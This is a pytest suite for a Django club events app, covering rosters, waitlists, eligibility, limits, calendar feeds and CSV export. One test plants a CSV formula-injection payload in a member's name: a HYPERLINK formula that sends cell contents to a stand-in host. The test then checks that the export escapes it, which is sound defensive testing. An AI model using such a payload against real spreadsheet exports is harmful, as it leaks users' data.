"""Events completeness: lock and complete (FR-44), role change (FR-111), limits and windows
(FR-39, FR-48, FR-62, FR-66), eligibility and openings (FR-53, FR-54, FR-80), CSV (FR-85),
filter and badges (FR-65), waitlist (FR-57), calendar feed (FR-59), cross-event view (FR-68),
display-only events (FR-45)."""

from datetime import time as dt_time
from datetime import timedelta

import pytest
from django.contrib.auth.models import Group
from django.core.management import call_command
from django.test import Client
from django.utils import timezone

from apps.accounts.models import User
from apps.comms.models import Outbox
from apps.credentials.models import CredentialType, LicenseRecord
from apps.events.models import (
    Captaincy,
    EligibilityRule,
    Event,
    Location,
    Opening,
    OperatingLimit,
    Position,
    RoleCapacity,
    SignUp,
    Slot,
    Waitlist,
)
from apps.events.services import lifecycle, waitlist
from apps.events.services.slots import generate_slots, limit_report
from apps.ops.models import ClubSetting

pytestmark = pytest.mark.django_db


def _user(email, level="member", **kw):
    u = User.objects.create_user(email, "pw-Testing-123", **kw)
    u.groups.set(Group.objects.filter(name=level))
    u.category = kw.get("category", "student")
    u.save()
    return u


def _licensed(u, cls="General"):
    LicenseRecord.objects.create(
        user=u,
        callsign=u.callsign or "N0TEST",
        operator_class=cls,
        status="active",
        expiry_date=timezone.now().date() + timedelta(days=900),
    )


def _station(u):
    from apps.credentials.models import SignedAgreement

    for key in ("station_access", "it_access"):
        ct, _ = CredentialType.objects.get_or_create(
            key=key, defaults={"label": key, "established_by": "agreement"}
        )
        SignedAgreement.objects.create(
            user=u,
            credential=ct,
            signer_name=u.full_name,
            state="approved",
            expires_on=timezone.now().date() + timedelta(days=400),
        )


def _event(start, hours=2, captain=None, state=Event.State.PUBLISHED):
    e = Event.objects.create(title="Sprint", state=state)
    e.start, e.end = start, start + timedelta(hours=hours)
    e.save(update_fields=["start", "end"])
    loc = Location.objects.create(event=e, name="Club station")
    pos = Position.objects.create(location=loc, name="Run")
    slots = []
    for h in range(hours):
        s = Slot.objects.create(
            position=pos, start=start + timedelta(hours=h), end=start + timedelta(hours=h + 1)
        )
        for role, n in (("operator", 1), ("mentor", 1), ("observer", 1)):
            RoleCapacity.objects.create(slot=s, role=role, capacity=n)
        slots.append(s)
    if captain:
        Captaincy.objects.create(event=e, user=captain)
    return e, slots


def test_lock_blocks_member_changes_and_complete_runs_automatically():
    now = timezone.now()
    cap = _user("cap@example.org", "officer")
    mem = _user("mem@example.org")
    e, slots = _event(now + timedelta(days=2), captain=cap)
    su = SignUp.objects.create(slot=slots[0], user=mem, role="observer")
    c = Client()
    c.force_login(cap)
    c.post(f"/events/{e.pk}/state/", {"what": "lock"})
    assert Event.objects.get(pk=e.pk).state == Event.State.LOCKED
    c.force_login(mem)
    body = c.get(f"/events/{e.pk}/").content.decode()
    assert "Locked" in body and "roster is frozen" in body
    r = c.post(f"/events/signup/{su.pk}/cancel/", {"confirmed": "yes"})
    assert r.status_code == 302 and SignUp.objects.filter(pk=su.pk).exists()
    r = c.post(f"/events/slot/{slots[1].pk}/signup/", {"role": "observer"})
    assert not SignUp.objects.filter(slot=slots[1], user=mem).exists()
    c.force_login(cap)
    c.post(f"/events/{e.pk}/state/", {"what": "unlock"})
    assert Event.objects.get(pk=e.pk).state == Event.State.PUBLISHED
    # automatic completion once the last slot has ended
    old, oslots = _event(now - timedelta(days=1), captain=cap)
    assert lifecycle.complete_ended(now) == 1
    assert Event.objects.get(pk=old.pk).state == Event.State.COMPLETED
    assert Event.objects.get(pk=e.pk).state == Event.State.PUBLISHED
    call_command("events_complete", "--now", now.isoformat())


def test_publish_with_announcement_reaches_members():
    now = timezone.now()
    cap = _user("cap@example.org", "officer")
    mem = _user("mem@example.org")
    e, _ = _event(now + timedelta(days=5), captain=cap, state=Event.State.DRAFT)
    c = Client()
    c.force_login(cap)
    c.post(f"/events/{e.pk}/publish/", {"announce": "yes"})
    assert Event.objects.get(pk=e.pk).state == Event.State.PUBLISHED
    # Its own category: turning off an officer's announcements no longer turns
    # off the club's calendar with them.
    assert Outbox.objects.filter(
        user=mem, category="event_published", subject__contains="Sprint"
    ).exists()


def test_role_change_warns_when_it_breaks_the_slot_and_tells_captains_inside_cutoff():
    now = timezone.now()
    cap = _user("cap@example.org", "officer")
    mem = _user("mem@example.org", callsign="N0MEM")
    _licensed(mem)
    _station(mem)  # the slot is viable on mem alone
    e, slots = _event(now + timedelta(hours=5), captain=cap)
    su = SignUp.objects.create(slot=slots[0], user=mem, role="operator")
    c = Client()
    c.force_login(mem)
    body = c.get(f"/events/{e.pk}/slot/{slots[0].pk}/").content.decode()
    assert "Change role to" in body
    r = c.post(f"/events/signup/{su.pk}/role/", {"role": "observer"})
    assert r.status_code == 200 and b"Change your role?" in r.content  # the only licensee
    # what the slot would need, in the roster's words, not its state's name
    assert b"the slot needs someone with" in r.content and b"not viable" not in r.content
    su.refresh_from_db()
    assert su.role == "operator"
    c.post(f"/events/signup/{su.pk}/role/", {"role": "observer", "confirmed": "yes"})
    su.refresh_from_db()
    assert su.role == "observer"
    m = Outbox.objects.get(user=cap, category="moved")
    assert "Role change inside the cutoff" in m.subject
    assert "from Operator to Observer" in m.body_html
    assert "The slot now needs someone with" in m.body_html and "not viable" not in m.body_html


def test_windows_and_limits_mark_over_limit_slots_and_show_on_health():
    now = timezone.now().replace(minute=0, second=0, microsecond=0)
    cap = _user("cap@example.org", "officer")
    e = Event.objects.create(title="SCR", state=Event.State.PUBLISHED)
    start = now + timedelta(days=3)
    e.start, e.end = start.replace(hour=13), start.replace(hour=13) + timedelta(days=2)
    e.save(update_fields=["start", "end"])
    loc = Location.objects.create(event=e, name="Station")
    pos = Position.objects.create(location=loc, name="Run")
    Captaincy.objects.create(event=e, user=cap)
    OperatingLimit.objects.create(event=e, max_hours_per_day=6, day_basis="utc", max_total_hours=10)
    days = [start.replace(hour=15) + timedelta(days=i) for i in (0, 1)]
    windows = [(d, d + timedelta(hours=7)) for d in days]  # 15:00-22:00, 7 h a day
    slots = generate_slots(e, [pos], minutes=60, windows=windows)
    assert all(15 <= s.start.hour < 22 for s in slots)
    report = limit_report(e)
    assert report["days"][0]["hours"] == 7.0 and report["days"][0]["over"]
    assert report["over_total"] and len(report["over_slot_ids"]) >= 1
    c = Client()
    c.force_login(cap)
    body = c.get(f"/events/{e.pk}/").content.decode()
    assert "over limit" in body and "Per day:" in body and "Export the roster" in body
    # Hours read as whole numbers wherever they are shown, as Coverage does
    manage = c.get(f"/events/{e.pk}/manage/slots/").content.decode()
    health = c.get("/events/health/").content.decode()
    for page in (body, manage, health):
        assert ".0 h" not in page and ".0<" not in page and " of 10.0" not in page
    assert " 7 h" in body and " 7 h" in manage and "total 14 h of 10" in manage
    # a range a day is set as the on-air hours, the generator fills them, and the
    # limits form saves
    r = c.post(
        f"/events/{e.pk}/limits/",
        {
            "max_hours_per_day": "6",
            "day_basis": "utc",
            "max_total_hours": "24",
            "min_break_minutes": "10",
        },
    )
    assert r.status_code == 302 and OperatingLimit.objects.get(event=e).max_total_hours == 24
    Slot.objects.filter(position=pos).delete()
    for d in days:
        c.post(
            f"/events/{e.pk}/on-air/",
            {
                "what": "range",
                "start": f"{d:%Y-%m-%dT%H:%M}",
                "end": f"{d + timedelta(hours=3):%Y-%m-%dT%H:%M}",
            },
        )
    r = c.post(
        f"/events/{e.pk}/slots/generate/",
        {
            "minutes": 60,
            "setup_slots": 0,
            "breakdown_slots": 0,
            "cap_operator": 1,
            "cap_mentor": 1,
            "cap_observer": 1,
        },
    )
    assert Slot.objects.filter(position=pos, kind="operating").count() == 6


def test_on_air_time_is_the_stations_clock_time_with_short_gaps_counted_in():
    """FR-39: positions on the air at once count once, and a gap shorter than the minimum break
    is on-air time, not a break."""
    day = (timezone.now() + timedelta(days=3)).replace(hour=10, minute=0, second=0, microsecond=0)
    e = Event.objects.create(title="SCR", state=Event.State.PUBLISHED)
    loc = Location.objects.create(event=e, name="Station")
    run, mult = (Position.objects.create(location=loc, name=n) for n in ("Run", "Mult"))
    OperatingLimit.objects.create(
        event=e, max_hours_per_day=2, day_basis="utc", min_break_minutes=10
    )

    def slot(pos, start, minutes):
        return Slot.objects.create(
            position=pos, start=start, end=start + timedelta(minutes=minutes)
        )

    slot(run, day, 60)  # 10:00-11:00
    late = slot(run, day + timedelta(minutes=65), 60)  # 11:05-12:05: a 5-minute gap, not a break
    report = limit_report(e)
    assert report["days"][0]["hours"] == 2.1 and report["days"][0]["over"]
    assert report["over_slot_ids"] == {late.pk}
    late.delete()
    slot(run, day + timedelta(hours=1), 60)  # Run 10:00-12:00
    slot(mult, day, 60), slot(mult, day + timedelta(hours=1), 60)  # Mult the same two hours
    report = limit_report(e)
    assert report["days"][0]["hours"] == 2.0 and not report["days"][0]["over"]
    assert report["total"] == 2.0 and not report["over_slot_ids"]
    slot(run, day + timedelta(hours=3), 60)  # 13:00-14:00, after a real break
    report = limit_report(e)
    assert report["days"][0]["hours"] == 3.0 and report["days"][0]["over"]


def test_eligibility_editor_and_openings_with_announcement():
    now = timezone.now()
    cap = _user("cap@example.org", "officer")
    stu = _user("stu@example.org", category="student")
    com = _user("com@example.org", category="community", callsign="N0COM")
    _licensed(com, "Technician")
    e, slots = _event(now + timedelta(days=4), captain=cap)
    c = Client()
    c.force_login(cap)
    body = "".join(
        c.get(f"/events/{e.pk}/manage/{t}/").content.decode() for t in ("rules", "slots")
    )
    assert "Who may sign up" in body and "Openings" in body and "Operating limits" in body
    c.post(
        f"/events/{e.pk}/eligibility/",
        {
            "cat_operator": ["student"],
            "class_mentor": "General",
            "minors_operator": "on",
            "minors_mentor": "on",
            "minors_observer": "on",
        },
    )
    assert EligibilityRule.objects.filter(event=e, slot__isnull=True).count() == 2
    from apps.events.services.eligibility import can_sign_up

    assert can_sign_up(stu, slots[0], "operator")[0]
    ok, reason = can_sign_up(com, slots[0], "operator")
    # A role and a category reach the reader as their labels
    assert not ok and reason == "Operator is limited to: Student"
    ok, reason = can_sign_up(com, slots[0], "mentor")
    assert not ok and reason == "Mentor needs a General or higher license"
    # slot-level override lets the community member operate this slot only
    c.post(
        f"/events/{e.pk}/slot/{slots[0].pk}/eligibility/",
        {"role": "operator", "minors_operator": "on"},
    )
    assert (
        can_sign_up(com, slots[0], "operator")[0] and not can_sign_up(com, slots[1], "operator")[0]
    )
    # openings: observer opens to everyone in an hour, announced
    opens = (now + timedelta(hours=1)).strftime("%Y-%m-%dT%H:%M")
    c.post(
        f"/events/{e.pk}/openings/add/", {"role": "observer", "opens_at": opens, "announce": "on"}
    )
    o = Opening.objects.get(event=e, role="observer")
    ok, reason = can_sign_up(stu, slots[0], "observer")
    assert not ok and "opens to you" in reason
    assert lifecycle.announce_openings(now) == 0
    assert lifecycle.announce_openings(now + timedelta(hours=2)) == 1
    assert Outbox.objects.filter(user=stu, category="opening").exists()
    o.refresh_from_db()
    assert o.announced_at is not None
    call_command("openings_announce", "--now", now.isoformat())


def test_a_slot_rule_names_the_role_and_credential_in_words():
    now = timezone.now()
    kid = _user("kid@example.org", under_18=True)
    e, slots = _event(now + timedelta(days=4))
    EligibilityRule.objects.create(event=e, slot=slots[0], role="operator", minors_allowed=False)
    EligibilityRule.objects.create(
        event=e, slot=slots[0], role="observer", required_credentials=["station_access"]
    )
    from apps.events.services.eligibility import can_sign_up

    # a captain signing a minor up is what reaches the slot's own rule
    ok, reason = can_sign_up(kid, slots[0], "operator", by_captain=True)
    assert not ok and reason == "Operator in this slot is not open to members under 18"
    ok, reason = can_sign_up(kid, slots[0], "observer", by_captain=True)
    assert not ok and reason == "Observer needs station access"


def test_waitlist_offer_accept_and_lapse():
    now = timezone.now()
    cap = _user("cap@example.org", "officer")
    a = _user("a@example.org")
    b = _user("b@example.org")
    d = _user("d@example.org")
    ClubSetting.objects.update_or_create(key="defaults.waitlist_offer_hours", defaults={"value": 2})
    e, slots = _event(now + timedelta(days=3), captain=cap)
    su = SignUp.objects.create(slot=slots[0], user=a, role="observer")  # observer seat now full
    c = Client()
    c.force_login(b)
    body = c.get(f"/events/{e.pk}/slot/{slots[0].pk}/").content.decode()
    assert "Join the waitlist" in body
    c.post(f"/events/slot/{slots[0].pk}/waitlist/", {"role": "observer"})
    c.force_login(d)
    c.post(f"/events/slot/{slots[0].pk}/waitlist/", {"role": "observer"})
    assert Waitlist.objects.filter(slot=slots[0], state="pending").count() == 2
    c.force_login(a)
    c.post(f"/events/signup/{su.pk}/cancel/", {"confirmed": "yes"})
    first = Waitlist.objects.get(user=b)
    assert (
        first.state == "offered"
        and Outbox.objects.filter(user=b, subject__contains="place opened").exists()
    )
    # "A observer place opened" read the stored key, with the wrong article
    offer = Outbox.objects.get(user=b, subject__contains="place opened")
    assert offer.subject.startswith("A place opened as Observer:")
    assert "a place as Observer in" in offer.body_html
    assert waitlist.expire_offers(now + timedelta(hours=1)) == 0
    assert waitlist.expire_offers(now + timedelta(hours=3)) == 1  # b lapsed, d offered
    assert Waitlist.objects.get(user=d).state == "offered"
    c.force_login(d)
    r = c.post(f"/events/waitlist/{Waitlist.objects.get(user=d).pk}/accept/")
    assert (
        r.status_code == 302
        and SignUp.objects.filter(slot=slots[0], user=d, role="observer").exists()
    )


def test_two_runs_at_once_announce_an_opening_once(monkeypatch):
    """A timer and a manage.py call ran openings_announce in the same second, and each
    member was told twice. Here the second run starts while the first is still sending."""
    now = timezone.now()
    stu = _user("stu@example.org")
    e, _ = _event(now + timedelta(days=4))
    Opening.objects.create(
        event=e, role="observer", opens_at=now - timedelta(minutes=1), announce=True
    )
    real, second = lifecycle.send, []

    def send(*args, **kwargs):
        if not second:
            second.append(None)
            second[0] = lifecycle.announce_openings(now)
        return real(*args, **kwargs)

    monkeypatch.setattr(lifecycle, "send", send)
    assert lifecycle.announce_openings(now) == 1 and second == [0]
    assert Outbox.objects.filter(user=stu, category="opening").count() == 1


def test_an_account_in_two_levels_is_announced_to_once():
    """A member who is also an officer got each publish and openings announcement twice, once
    per group that grants the directory."""
    now = timezone.now()
    both = _user("both@example.org")
    both.groups.add(Group.objects.get(name="officer"))
    e, _ = _event(now + timedelta(days=4))
    assert lifecycle.announce_published(both, e) == 1
    Opening.objects.create(
        event=e, role="observer", opens_at=now - timedelta(minutes=1), announce=True
    )
    lifecycle.announce_openings(now)
    assert Outbox.objects.filter(user=both, category="event_published").count() == 1
    assert Outbox.objects.filter(user=both, category="opening").count() == 1


def _racing(monkeypatch, other):
    """Run `other` once, inside the first offer_next, after it has read the next entry and
    before it writes the offer: offer_hours() sits between the two."""
    real, ran = waitlist.offer_hours, []

    def hours():
        if not ran:
            ran.append(None)
            ran[0] = other()
        return real()

    monkeypatch.setattr(waitlist, "offer_hours", hours)
    return ran


def test_a_cancellation_and_the_expiry_job_at_once_offer_a_place_once(monkeypatch):
    """offer_next runs from a request (a cancellation) and from the expiry job; two at the
    same moment offered the first in line the place twice."""
    now = timezone.now()
    b, d = _user("b@example.org"), _user("d@example.org")
    _, slots = _event(now + timedelta(days=3))
    for u in (b, d):
        Waitlist.objects.create(slot=slots[0], user=u, role="observer")
    ran = _racing(monkeypatch, lambda: waitlist.offer_next(slots[0], "observer", now))
    assert waitlist.offer_next(slots[0], "observer", now) is None and ran[0].user == b
    assert list(Waitlist.objects.filter(state="offered").values_list("user", flat=True)) == [b.pk]
    assert Outbox.objects.filter(subject__contains="place opened").count() == 1


def test_two_expiry_runs_at_once_lapse_each_offer_once(monkeypatch):
    """two runs of the expiry job holding the same list of lapsed offers. The second runs
    inside the first, after the first has read the list."""
    now = timezone.now()
    lapsed, nxt = {}, {}
    _, slots = _event(now + timedelta(days=3), hours=2)
    for i, s in enumerate(slots):
        lapsed[i] = Waitlist.objects.create(
            slot=s,
            user=_user(f"x{i}@example.org"),
            role="observer",
            state="offered",
            offered_at=now - timedelta(hours=3),
            offer_expires_at=now - timedelta(hours=1),
        )
        nxt[i] = Waitlist.objects.create(slot=s, user=_user(f"y{i}@example.org"), role="observer")
    second = _racing(monkeypatch, lambda: waitlist.expire_offers(now))
    first = waitlist.expire_offers(now)
    assert first + second[0] == 2  # each lapsed once, between the two runs
    assert Waitlist.objects.filter(state="expired").count() == 2
    assert Waitlist.objects.filter(state="offered").count() == 2  # the next in line, once each
    assert Outbox.objects.filter(subject__contains="place opened").count() == 2


def test_csv_filter_badges_feed_and_overview():
    now = timezone.now()
    cap = _user("cap@example.org", "officer")
    mem = _user("mem@example.org", first_name="Mo", last_name="Member", callsign="N0MEM")
    _licensed(mem)
    CredentialType.objects.get_or_create(
        key="station_access", defaults={"label": "Station", "established_by": "agreement"}
    )
    e, slots = _event(now + timedelta(days=3), captain=cap)
    SignUp.objects.create(slot=slots[0], user=mem, role="observer")  # unlicensed role: needs
    c = Client()
    c.force_login(cap)
    csv_body = c.get(f"/events/{e.pk}/roster.csv").content.decode()
    assert "Mo Member" in csv_body and "N0MEM" in csv_body and csv_body.count("\n") >= 3
    full = c.get(f"/events/{e.pk}/").content.decode()
    problems = c.get(f"/events/{e.pk}/?filter=problems").content.decode()
    # the switch: Every slot links back, Problems only is the page you are on
    assert (
        '<a href="?">Every slot' in problems
        and 'aria-current="true">Problems only' in problems
        and problems.count('class="r-cell') < full.count('class="r-cell')
    )
    c.force_login(mem)
    assert c.get(f"/events/{e.pk}/roster.csv").status_code == 404
    sked = c.get("/events/mine/").content.decode()
    assert "/events/feed/" in sked
    import re

    url = re.search(r'id="feed-url">(.*?)<', sked).group(1)
    path = url[url.index("/events/feed/") :]
    ics = Client().get(path)
    assert ics.status_code == 200 and b"BEGIN:VEVENT" in ics.content and b"Sprint" in ics.content
    assert Client().get("/events/feed/tampered.ics").status_code == 404
    c.force_login(cap)
    body = c.get("/events/health/").content.decode()
    assert "Sprint" in body and "Upcoming events, at a glance" in body
    c.force_login(mem)
    assert c.get("/events/health/").status_code == 404


def test_display_only_event_has_no_roster_and_lists_as_regular():
    cap = _user("cap@example.org", "officer")
    e = Event.objects.create(
        title="Tuesday Net",
        state=Event.State.PUBLISHED,
        display_only=True,
        repeats="weekly",
        repeat_weekday=1,
        meets_at=dt_time(20, 0),
        display_timezone="America/New_York",
    )
    c = Client()
    c.force_login(cap)
    body = c.get("/events/").content.decode()
    assert "Regular meetings and nets" in body and "Tuesdays, 8:00 PM E" in body  # EST or EDT
    body = c.get(f"/events/{e.pk}/").content.decode()
    assert "no roster, no sign-up" in body and "No slots yet" not in body
    r = c.post(
        "/events/new/",
        {
            "title": "Monthly meeting",
            "type": "other",
            "display_only": "on",
            "repeats": "monthly_weekday",
            "repeat_weekday": "0",
            "repeat_week": "1",
            "meets_at": "19:00",
            "description_html": "",
            "rules_url": "",
            "min_license_class": "",
        },
    )
    assert (
        r.status_code == 302
        and Event.objects.filter(title="Monthly meeting", display_only=True).exists()
    )


def test_the_slot_page_says_why_each_role_is_not_open_to_you():
    """FR-53: the roles you cannot take are listed with the reason, before any attempt."""
    tech = _user("tech@example.org")
    _licensed(tech, "Technician")
    e, slots = _event(timezone.now() + timedelta(days=4))
    EligibilityRule.objects.create(event=e, role="mentor", min_license_class="General")
    EligibilityRule.objects.create(event=e, role="operator", categories=["faculty"])
    c = Client()
    c.force_login(tech)
    url = f"/events/{e.pk}/slot/{slots[0].pk}/"
    body = c.get(url).content.decode()
    shown = body[body.index("Not open to you here") :]
    assert "Mentor needs a General or higher license" in shown
    assert "Operator is limited to: Faculty" in shown
    assert "Observer" not in shown, "an open role is the form's, not this list's"
    SignUp.objects.create(slot=slots[0], user=tech, role="observer")
    assert "Not open to you here" not in c.get(url).content.decode()


def test_the_roster_csv_does_not_let_a_cell_run_as_a_formula():
    """FR-85: names and notes are typed by members, and a spreadsheet runs a cell that starts with
    =, +, - or @ as a formula. Such a cell is written with a leading apostrophe, read as text."""
    import csv as _csv

    now = timezone.now()
    cap = _user("capf@example.org", "officer")
    mem = _user(
        "memf@example.org", first_name='=HYPERLINK("https://x.example/?"&A2,"open")', last_name="X"
    )
    e, slots = _event(now + timedelta(days=3), captain=cap)
    SignUp.objects.create(slot=slots[0], user=mem, role="observer", note="+1 bring the key")
    c = Client()
    c.force_login(cap)
    rows = list(_csv.reader(c.get(f"/events/{e.pk}/roster.csv").content.decode().splitlines()))
    cells = [cell for row in rows[1:] for cell in row]
    assert '\'=HYPERLINK("https://x.example/?"&A2,"open") X' in cells
    assert "'+1 bring the key" in cells
    assert not any(cell[:1] in "=+-@" for cell in cells if cell)


def test_the_roster_csv_costs_the_same_queries_however_many_signed_up():
    """FR-85: the export reads everyone's credentials at once, as the roster page does, rather
    than once per person per requirement; over a network to the database that is the difference."""
    from django.db import connection
    from django.test.utils import CaptureQueriesContext

    now = timezone.now()
    cap = _user("capq@example.org", "officer")
    counts = []
    for n in (2, 6):
        e, slots = _event(now + timedelta(days=3 + n), captain=cap)
        for i in range(n):
            u = _user(f"q{n}-{i}@example.org", first_name="Q", last_name=f"P{i}")
            SignUp.objects.create(slot=slots[0], user=u, role="observer")
        c = Client()
        c.force_login(cap)
        with CaptureQueriesContext(connection) as ctx:
            assert c.get(f"/events/{e.pk}/roster.csv").status_code == 200
        counts.append(len(ctx))
    assert counts[0] == counts[1], counts
